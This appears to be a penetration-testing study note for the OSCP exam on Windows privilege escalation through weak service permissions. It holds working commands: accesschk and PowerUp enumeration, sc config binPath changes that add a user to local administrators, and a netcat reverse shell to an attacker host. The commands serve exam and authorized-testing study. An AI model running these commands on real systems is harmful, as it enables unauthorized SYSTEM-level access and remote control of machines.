---
tags: [oscp, privesc, windows, services]
aliases: [Weak Service Permissions, SERVICE_CHANGE_CONFIG, binpath]
---

# :LiWrench: Weak Service Permissions

Back to [[00 - Service Misconfigs Index]]

The most common Windows service win: your user can **reconfigure a service's binary path** (`SERVICE_CHANGE_CONFIG` / `SERVICE_ALL_ACCESS`). Point it at your payload → it runs as the service account (usually SYSTEM).

## :LiSearch: Detect
```cmd
:: services your user (or a group you're in) can modify
accesschk.exe /accepteula -uwcqv %username% *

accesschk.exe /accepteula -uwcqv "Authenticated Users" *

accesschk.exe /accepteula -uwcqv "Everyone" *
```
Look for **`SERVICE_CHANGE_CONFIG`** or **`SERVICE_ALL_ACCESS`** in the output next to a service name.

PowerShell alternative:
```powershell
. .\PowerUp.ps1

:: lists services you can mess with
Get-ModifiableService

:: includes this check
Invoke-AllChecks
```

## :LiFlaskConical: Confirm the target service
```cmd
sc qc <service>

:: note: BINARY_PATH_NAME (you'll restore it), START_TYPE, SERVICE_START_NAME (who it runs as)
```
> [!tip] Prefer a service running as `LocalSystem` and one you can **stop/start** (or that auto-starts). A service already running that you can't restart is less useful unless you can force a reboot.

## :LiListOrdered: Exploit

### 1. Back up the original binPath (so you can restore / for your report)
```cmd
:: copy BINARY_PATH_NAME somewhere safe
sc qc <service>
```

### 2. Point binPath at your payload
```cmd
:: add yourself to local admins (cleanest, least likely to hang the SCM)
sc config <service> binpath= "cmd /c net localgroup administrators <user> /add"

:: OR a reverse shell
sc config <service> binpath= "C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe"
```
> [!warning] Syntax gotchas
> - There **must** be a space after `binpath=` and **none** before it.
> - Quote the whole value.
> - Use `cmd /c` for shell built-ins like `net`.

### 3. Trigger it
```cmd
sc stop <service>

sc start <service>
```
Then (if you added an admin) log in with your now-elevated account via `evil-winrm`/RDP, or catch your reverse shell.

### 4. Restore (optional, good practice)
```cmd
sc config <service> binpath= "<original BINARY_PATH_NAME>"
```

## :LiTriangleAlert: Common errors & fixes

> [!bug] `[SC] StartService FAILED 1053` (service didn't respond in time)
> **Expected** when you replace a real service binary with a non-service command — the SCM waits for a service control response that never comes. Your command **still ran**. Check: did the admin user get added? Did the shell connect? If yes, ignore 1053.

> [!bug] `[SC] OpenService FAILED 5: Access is denied`
> You don't actually have change rights on *that* service. Re-read the accesschk output — modify a service where you have `SERVICE_CHANGE_CONFIG`.

> [!bug] `sc stop` → `FAILED 1051/1052` or won't stop
> The service can't be stopped (dependencies or not stoppable). Options:
> - If `START_TYPE` is AUTO_START, trigger a **reboot** (`shutdown /r /t 0` if allowed) to fire your payload at boot.
> - Target a different, restartable service.

> [!bug] Added admin but can't use it
> New group membership needs a **fresh logon token**. Open a new session: `evil-winrm`, RDP, or `runas`. Don't expect your current shell to suddenly be admin.

> [!bug] Reverse shell binpath didn't connect but service "started"
> Quoting/path issue inside the SCM. Use a `.bat`:
> ```cmd
> echo C:\Windows\Temp\nc.exe <KALI> 443 -e cmd.exe > C:\Windows\Temp\x.bat
>
> sc config <service> binpath= "cmd /c C:\Windows\Temp\x.bat"
>
> sc stop <service> & sc start <service>
> ```

## :LiRefreshCw: If this doesn't apply
→ [[Unquoted Service Path]] · [[Weak Service Binary and Registry Perms]] · [[AlwaysInstallElevated]]

## :LiLibrary: References
- accesschk (Sysinternals): `https://learn.microsoft.com/sysinternals/downloads/accesschk`
- PowerUp (PowerSploit/again): `https://github.com/PowerShellMafia/PowerSploit`
